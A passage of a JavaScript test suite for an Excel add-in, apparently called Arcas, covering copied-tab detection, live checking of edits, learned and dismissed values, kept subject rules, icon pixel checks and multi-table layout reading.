  const time = Array.from({ length: 12 }, (_, i) => i);
  assert.deepEqual(measures(tab("A", [time, wave(1)])), [wave(1)], "a time axis is no measure");
  assert.deepEqual(measures(tab("A", [time.map((v) => -v), wave(1)])).length, 1, "nor one that only falls");
  const once = [9, ...time.slice(1)]; // rising all the way but its first step
  assert.deepEqual(measures(tab("A", [once])), [once], "a column that breaks its rise once is a measure");
  assert.equal(measures(tab("A", [wave(1, 10)])).length, 1, "10 numbers are enough");
  assert.equal(measures(tab("A", [wave(1, 9)])).length, 0, "9 are not");
  assert.equal(measures(tab("A", [[1, 2, 3, 4, 5, 1, 2, 3, 4, 5]])).length, 1, "5 different values are enough");
  assert.equal(measures(tab("A", [[1, 2, 3, 4, 1, 2, 3, 4, 1, 2]])).length, 0, "4 are not");
  assert.equal(measures(tab("A", [[...wave(1, 10), "n/a", "", true]])).length, 1, "text and blanks are skipped");
  const made = (k) => Array.from({ length: 10 }, (_, i) => [i < k ? "=RC[-1]" : null]);
  assert.equal(measures(tab("A", [wave(1, 10)], made(5))).length, 1, "half its numbers formulas: still a measure");
  assert.equal(measures(tab("A", [wave(1, 10)], made(6))).length, 0, "more than half: a copy by design");
  // the student's case: tab 3 has its own header over series 2's numbers
  const s1 = tab("Series 1", [time, wave(1)]), s2 = tab("Series 2", [time, wave(2)]), s3 = { ...tab("Series 3", [time, wave(2)]), columns: ["Seconds", "Response"] };
  assert.deepEqual(copiedTabs([s1, s2, s3]), [{ sheet: "Series 3", other: "Series 2", columns: 1, count: 12 }]);
  assert.deepEqual(copiedTabs([s1, s2, tab("Series 3", [time, wave(3)])]), [], "a shared time column alone is no copy");
  const age = wave(9);
  assert.deepEqual(copiedTabs([tab("A", [age, wave(1)]), tab("B", [age, wave(2)])]), [], "one shared column beside others that differ is no copy");
  assert.deepEqual(copiedTabs([tab("A", [wave(1), wave(2)]), tab("B", [wave(3)]), tab("C", [wave(2), wave(1)])]), [{ sheet: "C", other: "A", columns: 2, count: 24 }],
    "three tabs: the later one paired with the one it copies, its columns in any order");
  assert.deepEqual(copiedTabs([tab("A", [time]), tab("B", [time])]), [], "no measure, no copy");
  assert.deepEqual(copiedTabs([{ sheet: "A", measured: [wave(1)] }, tab("B", [wave(1)])]).map((p) => p.other), ["A"], "a tab's measures read before are used as they are");
  assert.equal(copiedSaid({ sheet: "Series 3", other: "Series 2", columns: 1, count: 1200 }),
    '"Series 3" holds the same 1,200 numbers as "Series 2", in the same order. If you meant to paste a different series there, the same one went in twice.');
  assert.equal(copiedSaid({ sheet: "B", other: "A", columns: 2, count: 24 }),
    '"B" holds the same 24 numbers as "A", in 2 columns, in the same order. If you meant to paste a different series there, the same one went in twice.');
  // a sheet whose data ends on Excel's last row (or the old one's) was likely cut off when it opened
  assert.equal(lastRowSaid(1048576), "This sheet's data reaches Excel's last row (1,048,576). If it came from a bigger file, the rows past it were cut off when it opened.");
  assert.equal(lastRowSaid(65536), "This sheet's data reaches Excel's last row (65,536). If it came from a bigger file, the rows past it were cut off when it opened.");
  for (const last of [65535, 1048575, 300, undefined]) assert.equal(lastRowSaid(last), "");
}

// AH-181: check as you work. An edit our own write made, or one from another person's copy, is never checked; a sheet
// past LIVE_ROWS rows is not checked as you type; both switches are on unless turned off; a finding is new only in a cell
// that was changed and not already found there for the same reason
{
  assert.equal(ignored({ source: "Local", triggerSource: "ThisLocalAddin" }, false), true, "our own write");
  assert.equal(ignored({ source: "Remote", triggerSource: "Unknown" }, false), true, "a co-author's edit");
  // AH-261: the user's edit while a scan runs (the open check, say) is checked right after it, never dropped; only an
  // Excel that names no trigger (older than 1.14) skips edits then, as it cannot tell ours from the user's
  assert.equal(ignored({ source: "Local", triggerSource: "Unknown" }, true), false, "AH-261: the user's edit while a scan runs");
  assert.equal(ignored({ source: "Local", triggerSource: "ThisLocalAddin" }, true), true, "our own write while a scan runs");
  assert.equal(ignored({ source: "Local" }, true), true, "while a scan, Accept or Undo runs, in an Excel that names no trigger");
  assert.equal(ignored({ source: "Local", triggerSource: "Unknown" }, false), false, "the user's own edit");
  assert.equal(ignored({ source: "Local" }, false), false, "the user's edit in an Excel older than 1.14 (no triggerSource)");
  assert.equal(LIVE_ROWS, 20000);
  assert.equal(liveable(20000), true);
  assert.equal(liveable(20001), false);
  const box = fakeStorage();
  assert.ok(liveOn() && soundOn(), "on unless turned off");
  box.set(K.LIVE_KEY, "0"); box.set(K.SOUND_KEY, "0");
  assert.ok(!liveOn() && !soundOn(), "off once turned off");
  box.set(K.LIVE_KEY, "1");
  assert.ok(liveOn());
  globalThis.localStorage = { getItem() { throw new Error("off"); } };
  assert.ok(liveOn() && soundOn(), "no storage: on");
  delete globalThis.localStorage;
  for (const [a, cell, at] of [["B12", "B12", true], ["B2:B41", "B30", true], ["B2:B41", "C30", false], ["Series 3!$B$2:$B$41", "B41", true], ["B2:B41", "B42", false],
    ["A1:B2, D4", "D4", true], ["C:C", "C9000", true], ["5:7", "Z6", true], ["5:7", "Z8", false], [undefined, "A1", false]]) assert.equal(inRange(a, cell), at, `${a} ${cell}`);
  const s = { columns: ["Item", "Units"], startRow: 0, startCol: 0, names: {} };
  const rows = [{ severity: null }, { severity: "Medium", magnitude: 2, cells: ["Units"], reason: "Units weird limit is 90; this is 900 (likely 90)" },
    { severity: "High", magnitude: 1, cells: ["Units"], reason: "Units weird limit is 90; this is -5 (likely 5)" },
    { severity: "Low", magnitude: 9, cells: ["Item"], reason: "Item is odd" }, { severity: "Medium", magnitude: 5, cells: ["Units"], reason: "Units weird limit is 90; this is 9000" }];
  // sheet rows: row i is sheet row i + 2 (the header on row 1)
  assert.deepEqual(findingsAt(rows, s, {}, ["B3:B6"]).map((f) => f.cell), ["B4", "B6", "B3"], "surest first, then biggest");
  assert.deepEqual(findingsAt(rows, s, {}, ["B3:B4"]).map((f) => f.cell), ["B4", "B3"], "only in the cells changed");
  assert.deepEqual(findingsAt(rows, s, { 2: "dismissed" }, ["B3:B6"]).map((f) => f.cell), ["B6", "B3"], "never a row fixed or dismissed");
  assert.deepEqual(findingsAt(rows, s, {}, ["A5"]).map((f) => f.cell), ["A5"]);
  // AH-228 P-13 (was 'Sheet "Series 3", cell B4: Very likely wrong. ...'): the cell changed, then the one that looks wrong
  assert.equal(noteSaid("Series 3", findingsAt(rows, s, {}, ["B4"])[0], 0, {}), "You changed B4 on Series 3. It looks wrong: Units is -5, below its usual limit of 90 (likely 5).");
  const two = [{ severity: "Medium", magnitude: 1, cells: ["Units", "Item"], reason: "Item 7 does not add up: Units × 2 = 1800; Units weird limit is 90; this is 900" }];
  assert.equal(noteSaid("Sales", findingsAt(two, s, {}, ["B2"])[0], 0), "You changed B2 on Sales. It looks wrong: Units is 900, above its usual limit of 90.", "the line about the changed cell");
  assert.equal(noteSaid("Sales", findingsAt(two, s, {}, ["A2"])[0], 0), "You changed A2 on Sales. It looks wrong: Item 7 does not add up: Units × 2 = 1800.");
  // the line about another cell of the row names that cell: Units typed 99999 in B, its Total in C changed by the edit
  const s3 = { columns: ["Item", "Units", "Total"], startRow: 0, startCol: 0, names: {} };
  const nines = [{ severity: "Medium", magnitude: 1, cells: ["Units", "Total"], reason: "Units 99999 is all 9s: often a stand-in for no value (over twice the next highest, 90)" }];
  const f3 = findingsAt(nines, s3, {}, ["C2"])[0];
  assert.deepEqual([f3.cell, wrongAt(f3)[1]], ["C2", "B2"]);
  assert.equal(noteSaid("Sales", f3, 0), "You changed C2. B2 on Sales looks wrong: Units 99999 is all 9s: often a stand-in for no value (over twice the next highest, 90).");
  assert.equal(noteSaid("Sales", { ...findingsAt(rows, s, {}, ["A5"])[0] }, 2), "You changed A5 on Sales. It is worth a check: Item is odd. And 2 more in what you changed.");
  // AH-337: a sum that blames no cell (a P&L's Revenue, Adjustments and Net disagree) blames none in the note either: the
  // first cell it names (Revenue, on the sheet first) is not the slip
  const disagree = { reason: "Revenue 7047, Adjustments -117 and Net 0 do not add up: Net = Revenue + Adjustments, off by 6930", severity: "Medium",
    spots: [["Revenue", "A10"], ["Adjustments", "B10"], ["Net", "C10"]] };
  for (const [column, cell] of [["Net", "C10"], ["Adjustments", "B10"]])
    assert.equal(noteSaid("Sheet1", { ...disagree, column, cell }, 0),
      `You changed ${cell} on Sheet1. It looks wrong: Revenue 7047, Adjustments -117 and Net 0 do not add up: Net = Revenue + Adjustments, off by 6930.`);
  // AH-228 P-14: the note offers the row's card only when the list holds that very row of that sheet, as sized now
  const w = { sheet: "Sales", cell: "B2", i: 0, rows: 300 };
  assert.ok(inList(w, { sheet: "Sales", rows: 300, order: [4, 0] }));
  assert.ok(!inList(w, { sheet: "Sales", rows: 301, order: [0] }) && !inList(w, { sheet: "Other", rows: 300, order: [0] }) && !inList(w, { sheet: "Sales", rows: 300, order: [3] }));
  assert.ok(!inList({ sheet: "Sales" }, { sheet: "Sales", rows: 300, order: [0] }) && !inList(w, { sheet: undefined, rows: undefined, order: undefined }), "a note with no row, or no list: Check the whole sheet");
  assert.equal(checkedSaid("Series 3", ["B12"]), 'Checked B12 on "Series 3": nothing unusual.');
  assert.equal(checkedSaid("Series 3", ["B2:B500"]), 'Checked B2:B500 on "Series 3": nothing unusual.');
  assert.equal(checkedSaid("S", ["A1", "B2", "A1", "C3", "D4", "E5"]), 'Checked A1, B2, C3 and 2 more on "S": nothing unusual.', "each address once, 3 named");
  // AH-218: a finding about the row still being typed (a blank not filled yet, a total whose parts are coming) waits while
  // the selected cell is on that row of that sheet; a slip in one cell's own value never waits. Nothing is dropped: it is
  // said when the selection leaves the row, or after HOLD
  for (const [a, row, on] of [["C12", 12, true], ["$B$12:$D$12", 12, true], ["B11:D13", 12, true], ["C13", 12, false], ["12:12", 12, true],
    ["Series 3!$C$12", 12, true], ["C:C", 12, false], ["A1:B2, D12", 12, true], [undefined, 12, false]]) assert.equal(onRow(a, row), on, `onRow ${a} ${row}`);
  const blankAt = { cell: "C12", kinds: [["blank", "Units"]] }, sumAt = { cell: "E12", kinds: [["sum", "Total"], ["blank", "Units"]] };
  const typo = { cell: "B12", kinds: [["spelling", "Region"]] }, mixed = { cell: "C12", kinds: [["blank", "Units"], ["limits", "Total"]] };
  assert.ok(heldBack([blankAt], { id: "Sales", address: "D12" }, "Sales"), "AH-218: a blank on the row being typed waits");
  assert.ok(heldBack([blankAt, sumAt], { id: "Sales", address: "F12" }, "Sales"), "AH-218: and a total on it whose parts are coming");
  assert.ok(!heldBack([blankAt], { id: "Sales", address: "C13" }, "Sales"), "AH-218: said once the selection left the row");
  assert.ok(!heldBack([blankAt], { id: "Other", address: "C12" }, "Sales"), "AH-218: or is on another sheet");
  assert.ok(!heldBack([blankAt], null, "Sales"), "AH-218: no selection heard yet: said at once");
  assert.ok(!heldBack([typo], { id: "Sales", address: "C12" }, "Sales"), "AH-218: a spelling slip on the row being typed is said at once");
  assert.ok(!heldBack([mixed], { id: "Sales", address: "C12" }, "Sales"), "AH-218: a row with any check of one cell's value is said at once");
  assert.ok(!heldBack([blankAt, { cell: "C30", kinds: [["blank", "Units"]] }], { id: "Sales", address: "C12" }, "Sales"), "AH-218: one on another row is said at once");
  assert.ok(!heldBack([{ cell: "C12" }], { id: "Sales", address: "C12" }, "Sales") && !heldBack([], { id: "Sales", address: "C12" }, "Sales"), "AH-218: no kinds, or nothing found: never held");
  assert.deepEqual([...ROW_KINDS].sort(), ["balance", "blank", "duplicate", "group", "record", "rule", "subtotal", "sum"], "AH-218: the checks about a row's whole, never one cell's value");
  assert.ok(heldBack([{ cell: "E12", kinds: [["rule", "Net"]] }], { id: "Sales", address: "B12" }, "Sales"), "AH-218: a row against a subject rule the sheet kept (AH-217) waits while it is typed");
  assert.ok(!heldBack([{ cell: "E12", kinds: [["rule", "Net"], ["spelling", "Region"]] }], { id: "Sales", address: "B12" }, "Sales"), "AH-218: beside a spelling slip, said at once");
  assert.ok([...ROW_KINDS].every((k) => !ONE_CELL.has(k)), "AH-218: no check of one cell's own value waits");
  assert.equal(HOLD, 20000, "AH-218: said after 20 s at most, so it is never lost");
  // AH-220: with a shared runtime a finding brings the closed pane back, once an edit burst, never to chase a person who
  // closed it again soon after; every condition tested alone, each at its limit
  const p = { shared: true, hidden: true, on: true, ring: true, alone: false, burst: 4, last: 3 };
  assert.ok(reopens(p), "AH-220: a finding with the pane closed brings it back");
  for (const [k, v, why] of [["shared", false, "an Excel without SharedRuntime 1.1"], ["hidden", false, "the pane already open"], ["on", false, "Check as you work off"],
    ["ring", false, "a note that is no finding (a sheet too big)"], ["alone", true, "a person who closed it again soon after"], ["last", 4, "a second time in one edit burst"]])
    assert.ok(!reopens({ ...p, [k]: v }), `AH-220: never for ${why}`);
  assert.ok(reopens({ ...p, burst: 5, last: 4 }) && reopens({ ...p, burst: 1, last: -1 }), "AH-220: each new edit burst may bring it back once");
  assert.equal(NOT_AGAIN, 60000, "AH-220: closed within a minute of Arcas opening it, the pane is left alone");
  assert.ok(leftAlone(1000, 1000 + NOT_AGAIN - 1), "AH-220: closed just under a minute after Arcas opened it: left alone");
  assert.ok(!leftAlone(1000, 1000 + NOT_AGAIN), "AH-220: closed a minute or more after: Arcas may open it again");
  assert.ok(!leftAlone(0, 5), "AH-220: a pane the person opened and closed is never taken as left alone");
}
// AH-261: a workbook is checked when it opens only when Check as you work is on, the workbook holds Arcas's last check (a
// workbook Arcas never saw is left alone), the sheet in front is the one that check read, and it is no bigger now than a
// sheet checked as you type
{
  const last = { sheet: "Sales", at: 1, level: 5, rows: 300, high: 1, medium: 2, low: 3 };
  assert.ok(checkOnOpen(true, last, "Sales", 300), "AH-261: a checked workbook on its sheet, Check as you work on: checked when it opens");
  assert.ok(!checkOnOpen(false, last, "Sales", 300), "AH-261: Check as you work off: never");
  assert.ok(!checkOnOpen(true, null, "Sales", 300), "AH-261: a workbook Arcas never checked: never");
  assert.ok(!checkOnOpen(true, last, "Notes", 300), "AH-261: another tab in front: never (only the sheet Arcas checked is read)");
  assert.ok(checkOnOpen(true, last, "Sales", LIVE_ROWS), "AH-261: the sheet now of exactly LIVE_ROWS rows is checked");
  assert.ok(!checkOnOpen(true, last, "Sales", LIVE_ROWS + 1), "AH-261: grown past LIVE_ROWS since: it waits for Find problems, as Check as you work does");
}
// AH-220: Arcas never starts by itself with a workbook (Office.addin.setStartupBehavior): only a workbook whose pane the
// person opened has a page that listens, so the pane is never opened for a workbook that never ran Arcas
for (const [f, src] of paneSrc) assert.ok(!src.includes("setStartupBehavior"), `AH-220: ${f} never sets Arcas to start with the workbook`);


// AH-205: a Dismiss teaches the sheet the values its one-cell checks named, as codes, never the values; "Stop checking"
// keeps [kind, column]; both turned back into the /scan's `learned` from the sheet itself, capped as the engine takes it
{
  const s = { columns: ["Glass", "Units", "Total"], rows: [["Highball Glass", 7777, 10], ["Highball glass", 5, 10], ["Highball Glass", 7777, 1234.5], ["", 5, 10]] };
  const kinds = [["spelling", "Glass"], ["limits", "Units"], ["sum", "Total"], ["blank", "Glass"], ["limits", null]];
  const pairs = taught(kinds, s.columns, s.rows[0]);
  assert.deepEqual(pairs, [["Glass", hash("Highball Glass")], ["Units", hash("7777")]], "only the one-cell checks of a value teach: never a sum, a blank, a column-less reason");
  assert.ok(!JSON.stringify(pairs).includes("Highball") && !JSON.stringify(pairs).includes("7777"), "codes, never the values");
  assert.deepEqual(taught([["spelling", "Glass"]], s.columns, s.rows[3]), [], "a blank is never learned");
  assert.deepEqual(taught([["spelling", "Glass"]], s.columns, ["x".repeat(TEXT + 1)]), [], "nor a value longer than the engine takes");
  assert.deepEqual(taught([["spelling", "Glass"]], s.columns, ["x".repeat(TEXT)]).length, 1, "one at the very limit is");
  assert.deepEqual(learnedOf(s, pairs, []), { accept: [["Glass", "Highball Glass"], ["Units", "7777"]], ignore: [] }, "each code back to the value it was made from, once");
  assert.equal(learnedOf(s, [], []), null, "nothing learned: nothing sent");
  assert.equal(learnedOf({ columns: ["Units"], rows: [[5]] }, pairs, []), null, "a value no longer in the sheet is not sent");
  assert.deepEqual(learnedOf(s, [], [["limits", "Units"], ["limits", "Gone"]]), { accept: [], ignore: [["limits", "Units"]] }, "a column no longer in the sheet is not sent");
  const many = { columns: ["V"], rows: Array.from({ length: SENT + 1 }, (_, k) => [`v${k}`]) };
  assert.equal(learnedOf(many, many.rows.map(([v]) => ["V", hash(v)]), []).accept.length, SENT, "at most what the engine takes");
  assert.deepEqual(stoppable([["limits", null], ["spelling", "Glass"]]), ["spelling", "Glass"]);
  assert.equal(stoppable([["nonsense", "Glass"]]), null);
  assert.equal(stoppable(undefined), null);
  assert.ok([...ONE_CELL].every((k) => KIND_WORDS[k]) && !["sum", "order", "date_order", "record", "balance", "duplicate", "formula", "blank", "key"].some((k) => ONE_CELL.has(k)),
    "a one-cell check never silences a row's arithmetic, an order, a record, a formula, a duplicate or a blank");
  // the book: once each, newest last, capped, a sheet named __proto__ kept apart; a crafted workbook's junk dropped
  let book = learnIn(Object.create(null), "S", [["A", "abc"], ["A", "abc"]]);
  assert.deepEqual(book.S, [["A", "abc"]]);
  book = learnIn(book, "S", [["A", "abc"]], true);
  assert.ok(!("S" in book), "Undo of a Dismiss takes out what it taught");
  book = learnIn(Object.create(null), "S", Array.from({ length: LEARN_CAP + 1 }, (_, k) => ["A", k.toString(36)]));
  assert.equal(book.S.length, LEARN_CAP, "capped per sheet");
  const junk = asLearned({ __proto__: [["A", "abc"]], S: [["A", "abc"], ["A", 7], [1, "x"], "x", ["A", "b", "c"]], T: "x" }, (x) => typeof x === "string", (c) => typeof c === "string");
  assert.deepEqual(Object.keys(junk), ["S"]);
  assert.deepEqual(junk.S, [["A", "abc"]]);
}

// AH-217: a subject rule that held is kept as its kind and the headers it names, never a cell, the AI's words or a count;
// one that did not hold or had too few rows is never kept; at most MAX a sheet and SHEETS sheets; a crafted workbook's
// junk dropped; the card of a row against a kept rule writes nothing and says why
{
  const answer = (kind, holds, named) => ({ kind, why: "<b>x</b>", said: "s", held: 29, total: 30, holds, target: null, first: null, then: null,
    value: null, when: null, after: null, id: null, parent: null, plus: [], minus: [], factors: [], ...named });
  const net = answer("sum", true, { target: "Net", plus: ["Debit"], minus: ["Credit"] });
  const out = { rules: [net, answer("order", false, { first: "A", then: "B" }), { ...answer("product", false, { target: "C", factors: ["A", "B"] }), total: 6 },
    answer("order", true, { first: "Ship", then: "Arrive" }), answer("nonsense", true, { target: "Net" })] };
  assert.deepEqual(heldOf(out), [{ kind: "sum", target: "Net", plus: ["Debit"], minus: ["Credit"] }, { kind: "order", first: "Ship", then: "Arrive" }],
    "only the rules that held, as their kind and headers: never the AI's words, a count, a rule that did not hold or an unknown kind");
  assert.deepEqual(heldOf({}), []);
  assert.equal(heldOf({ rules: Array.from({ length: RULES_MAX + 1 }, () => net) }).length, RULES_MAX, "at most MAX a sheet");
  assert.equal(heldOf({ rules: Array.from({ length: RULES_MAX }, () => net) }).length, RULES_MAX, "exactly MAX kept");
  assert.ok(ruleOf({ kind: "order", first: "x".repeat(HEADER), then: "B" }), "a header at its very limit is kept");
  assert.equal(ruleOf({ kind: "order", first: "x".repeat(HEADER + 1), then: "B" }), null, "a longer one never: the AI was never sent it");
  assert.equal(ruleOf({ kind: "sum", target: "N", plus: ["A", 7] }), null, "a header that is not text");
  const book = asRules({ __proto__: [net], S: [net, { kind: "x" }, "x", null], T: "x", U: [] });
  assert.deepEqual(Object.keys(book), ["S"]);
  assert.deepEqual(book.S, [{ kind: "sum", target: "Net", plus: ["Debit"], minus: ["Credit"] }], "a crafted workbook's junk is dropped");
  let kept = keepIn(book, "S", [{ kind: "order", first: "A", then: "B" }]);
  assert.deepEqual(kept.S, [{ kind: "order", first: "A", then: "B" }], "a new press replaces the sheet's rules");
  kept = keepIn(kept, "S", []);
  assert.ok(!("S" in kept), "a press where none held keeps none");
  for (let k = 0; k <= RULE_SHEETS; k++) kept = keepIn(kept, `S${k}`, [net]);
  assert.equal(Object.keys(kept).length, RULE_SHEETS, "at most SHEETS sheets, the oldest dropped");
  assert.ok(!("S0" in kept) && `S${RULE_SHEETS}` in kept);
  const lines = rulesLines({ sent: 3, headers: 3, rules: [net, answer("order", true, { first: "Ship", then: "Arrive" })], rows: [] }, ["Debit", "Credit", "Net"], 0, 0);
  assert.equal(lines[0], "Arcas keeps the 2 rules that held in this workbook and checks them in every scan of this sheet, with no AI.");
  assert.equal(rulesLines({ sent: 3, headers: 3, rules: [net], rows: [] }, ["A"], 0, 0)[0], "Arcas keeps the rule that held in this workbook and checks it in every scan of this sheet, with no AI.");
  assert.equal(KIND_WORDS.rule, "subject rules");
  const reason = "Net 201.17 is not Debit − Credit (151.17): a rule the AI read from your headers, true on 29 of 30 rows.";
  const fix = recommendFix(["Debit", "Credit", "Net"], [[null, 50, 201.17]], 0, {}, reason, 0, 0, {}, null, {}, {});
  assert.deepEqual(fix.changes, [], "which cell is wrong is unknown: nothing written");
  assert.ok(fix.explanation.startsWith("Net 201.17 is not Debit − Credit (151.17): a rule the AI read from your headers, true on 29 of 30 rows: one mistyped cell"), fix.explanation);
}

// AH-203: the 16 and 32 px icons (ribbon, favicon, the exe's) are the mark's coin, read pixel by pixel: round (its corners
// empty), every row its own mirror image, the gold only in the ring (the A has no gold tile), and the A's rows in the true
// wine and navy; at 16 px every pixel is one of the coin's colours (it is placed pixel by pixel)
{
  const rgba = (file) => { // an 8-bit RGB or RGBA PNG, as Chromium writes it (RGB when every pixel is opaque)
    const b = readFileSync(new URL(file, import.meta.url)), w = b.readUInt32BE(16), h = b.readUInt32BE(20), parts = [];
    assert.ok(b[24] === 8 && (b[25] === 2 || b[25] === 6) && b[28] === 0, `${file}: not an 8-bit RGB or RGBA PNG`);
    const n = b[25] === 6 ? 4 : 3;
    for (let i = 8; i < b.length; i += 12 + b.readUInt32BE(i)) if (b.toString("latin1", i + 4, i + 8) === "IDAT") parts.push(b.subarray(i + 8, i + 8 + b.readUInt32BE(i)));
    const raw = inflateSync(Buffer.concat(parts)), out = Buffer.alloc(w * h * n), row = w * n;
    for (let y = 0; y < h; y++) for (let x = 0; x < row; x++) {
      const f = raw[y * (row + 1)], v = raw[y * (row + 1) + 1 + x], a = x >= n ? out[y * row + x - n] : 0, up = y ? out[(y - 1) * row + x] : 0, c = x >= n && y ? out[(y - 1) * row + x - n] : 0;
      const p = a + up - c, pr = Math.abs(p - a) <= Math.abs(p - up) && Math.abs(p - a) <= Math.abs(p - c) ? a : Math.abs(p - up) <= Math.abs(p - c) ? up : c;
      out[y * row + x] = (v + [0, a, up, (a + up) >> 1, pr][f]) & 255;
    }
    return { w, h, px: (x, y) => [...out.subarray((y * w + x) * n, (y * w + x) * n + 3), n === 4 ? out[(y * w + x) * n + 3] : 255] };
  };
  const hex = (p) => "#" + p.slice(0, 3).map((v) => v.toString(16).padStart(2, "0")).join("").toUpperCase();
  const STEPS = ["#6B1E2E", "#5B1E30", "#4B1C35", "#371C3A", "#211B3C", "#0C1938"], GOLD = "#997D3A";
  for (const n of [16, 32]) {
    const { w, h, px } = rgba(`assets/crest4-${n}.png`), c = w / 2, seen = new Set();
    for (const [x, y] of [[0, 0], [w - 1, 0], [0, h - 1], [w - 1, h - 1]]) assert.equal(px(x, y)[3], 0, `crest4-${n}.png: a corner is not empty`);
    for (let y = 0; y < h; y++) for (let x = 0; x < w; x++) {
      const p = px(x, y), q = px(n === 16 ? w - 1 - x : w - 1 - x, y);
      if (n === 16) assert.deepEqual(p, q, `crest4-16.png: row ${y} is not its own mirror image`);
      if (p[3] === 255) seen.add(hex(p));
      if (hex(p) === GOLD && p[3] === 255) assert.ok(Math.hypot(x + 0.5 - c, y + 0.5 - c) > c * 0.75, `crest4-${n}.png: gold inside the ring at ${x},${y}`);
    }
    assert.ok(seen.has(GOLD) && seen.has(STEPS[0]) && seen.has(STEPS[5]), `crest4-${n}.png: no gold ring, wine top or navy foot`);
    if (n === 16) assert.deepEqual([...seen].filter((k) => k !== GOLD && k !== "#EEE9DD" && !STEPS.includes(k)), [], "crest4-16.png: a pixel outside the coin's colours");
  }
}

// AH-203: on navy (the pane's header and footer, its privacy and support pages) no box round the mark: John, "no white box
// in the Excel pane header or footer ... visible at 100%". The mark is its paper coin in a gold ring (crest4-coin.svg): the
// tiles in their true steps, wine to navy (tints drawn for navy read "way too bright"), a gold ring, no square plate; the
// header draws it inline (its ring sweeps once) and every other place shows the file, never a paper icon
{
  const STEPS = ["#6B1E2E", "#5B1E30", "#4B1C35", "#371C3A", "#211B3C", "#0C1938"];
  const coin = file("assets/crest4-coin.svg");
  const tiles = [...coin.matchAll(/data-part="tile" data-row="(\d)"[^>]*fill="(#[0-9A-F]{6})"/g)];
  assert.ok(tiles.length === 14 && tiles.every(([, r, f]) => f === STEPS[+r]), "crest4-coin.svg: not 14 tiles in their true steps, wine to navy");
  assert.ok(/data-part="ring"[^>]*stroke="#997D3A"/.test(coin) && /data-part="disc"/.test(coin) && !/<rect\b(?![^>]*height="31")[^>]*fill="#F7F5F0"/.test(coin), "crest4-coin.svg: no gold ring or disc, or a square plate");
  const head = /<span class="mark">(<svg class="coin"[\s\S]*?<\/svg>)<\/span>/.exec(html);
  assert.ok(head && head[1].replace(/^<svg [^>]*>/, "") === coin.trim().replace(/^<svg [^>]*>/, ""), "taskpane.html: the header's mark is not crest4-coin.svg");
  for (const page of ["taskpane.html", "privacy.html", "support.html"]) {
    const html = file(page).replace(/<link[^>]*>/g, "");
    assert.ok(!/crest4-(16|32|64|80)\.png/.test(html), `${page}: a paper icon on the navy band (a white box)`);
  }
}

// AH-212: a power user's sheet is seldom one table. The layout reader finds each table: a small one above the main one,
// a header of two rows (Jan, Feb, Mar under a merged Costs), a label merged down its group, subtotal and notes rows sent
// blank (the engine's summary_rows skips a blank row), a table beside it past a blank column, a table stacked below past
// blank rows, and it names the cells that hold no table
{
  const W = 9, row = (...v) => [...v, ...Array(W - v.length).fill("")], none = () => Array(W).fill(null);
  const V = [row("Cost report Q3"), row("Region", "Rate"), row("North", 0.2), row("South", 0.3), row(),
    row("Group", "Item", "Costs", "", "", "Total", "", "Owner", "Hours"), row("", "", "Jan", "Feb", "Mar", "", "", "Ann", 5)];
  const F = V.map(none);
  for (const [g, items] of [["East", ["a", "b", "c"]], ["West", ["d", "e", "f"]]]) {
    items.forEach((it, k) => { V.push(row(k ? "" : g, it, 1 + k, 2 + k, 3 + k, 6 + 3 * k, "", ...(V.length < 9 ? ["Bob", 6] : []))); F.push(none()); });
    V.push(row("", `Subtotal ${g}`, 6, 9, 12, 27));
    F.push(Object.assign(none(), { 2: "=SUM(R[-3]C:R[-1]C)", 3: "=SUM(R[-3]C:R[-1]C)", 4: "=SUM(R[-3]C:R[-1]C)", 5: "=SUM(R[-3]C:R[-1]C)" }));
  }
  V.push(row("", "Costs are in thousands of US dollars, before tax"));
  F.push(none());
  V.push(row(), row(), row("Pass mark", 40), row(), row("Leave requests"), row("Request", "From", "Days"),
    ...Array.from({ length: 4 }, (_, k) => row(`R${k}`, 46000 + k, 2 + k)));
  while (F.length < V.length) F.push(none());
  const merged = ["A1:I1", "A6:A7", "B6:B7", "C6:E6", "F6:F7", "A8:A10", "A12:A14"];
  const { tables, unread } = tablesFromGrid(V, null, 0, 0, F, { merged });
  assert.deepEqual(tables.map((t) => [t.startRow, t.startCol, t.columns]), [
    [1, 0, ["Region", "Rate"]],
    [6, 0, ["Group", "Item", "Costs Jan", "Costs Feb", "Costs Mar", "Total"]],
    [5, 7, ["Owner", "Hours"]],
    [21, 0, ["Request", "From", "Days"]]], "AH-212: four tables, each at its own place, a header of two rows named from both");
  const main = tables[1];
  assert.equal(main.rows.length, 9, "the main table's data: rows 8 to 16");
  assert.deepEqual(main.layout, [3, 7, 8], "AH-212: the two subtotals and the notes row are no records");
  assert.deepEqual(main.fills, [[1, 0, "East"], [2, 0, "East"], [5, 0, "West"], [6, 0, "West"]], "AH-212: a label merged down its group, for the scan only");
  assert.equal(main.rows[1][0], "", "the sheet's own values are kept: what Accept and Undo compare");
  const sent = sentOf(main);
  assert.deepEqual(sent.rows[1].slice(0, 2), ["East", "b"]);
  assert.ok(sent.rows[3].every((v) => v === "") && sent.calc[3][2] === "=SUM(R[-3]C:R[-1]C)",
    "a subtotal goes to the engine blank, its formulas kept: the engine judges it by them (AH-213)");
  assert.deepEqual(sentOf(tables[0]).rows, tables[0].rows, "a table with no layout row is sent as it is");
  assert.deepEqual(unread, ["A19:B19"], "AH-212: a label and its number with no header are no table, and said");
  // a column that writes its summary formula on most rows (a rolling average) is a column of its own, never a subtotal;
  // a summary formula the column writes on a quarter of its rows still is
  {
    const G = [row("Title"), row(), row("Day", "Sales", "Avg 3"), ...Array.from({ length: 8 }, (_, k) => row(`d${k}`, 10 + k, 11))];
    const R = G.map(none);
    const at = (rows) => { R.forEach((r, k) => (r[2] = k > 2 && rows.includes(k) ? "=AVERAGE(R[-2]C:R[-1]C)" : null)); return tablesFromGrid(G, null, 0, 0, R, { merged: ["A1:C1"] }).tables[0].layout; };
    assert.deepEqual(at([3, 4, 5, 6, 7, 8, 9, 10]), [], "AH-212: a rolling average on every row is no subtotal");
    assert.deepEqual(at([5, 9]), [2, 6], "AH-212: a summary formula on 2 rows is each a subtotal");
  }
  // a header of two rows: day numbers under a merged Q1 and an unmerged Q2 (a month of one week has no merge); a first data
  // row with a blank under a header is no second header row
  {
    const G = [["Item", "Q1", "", "Q2"], ["", 1, 2, 3], ["a", 4, 5, 6], ["b", 7, 8, 9], ["", "", "", ""], ["Code", "Qty", "Note", ""], ["x", 5, "", ""], ["y", 6, "ok", ""]];
    const [q, c] = tablesFromGrid(G, null, 0, 0, null, { merged: ["B1:C1"] }).tables;
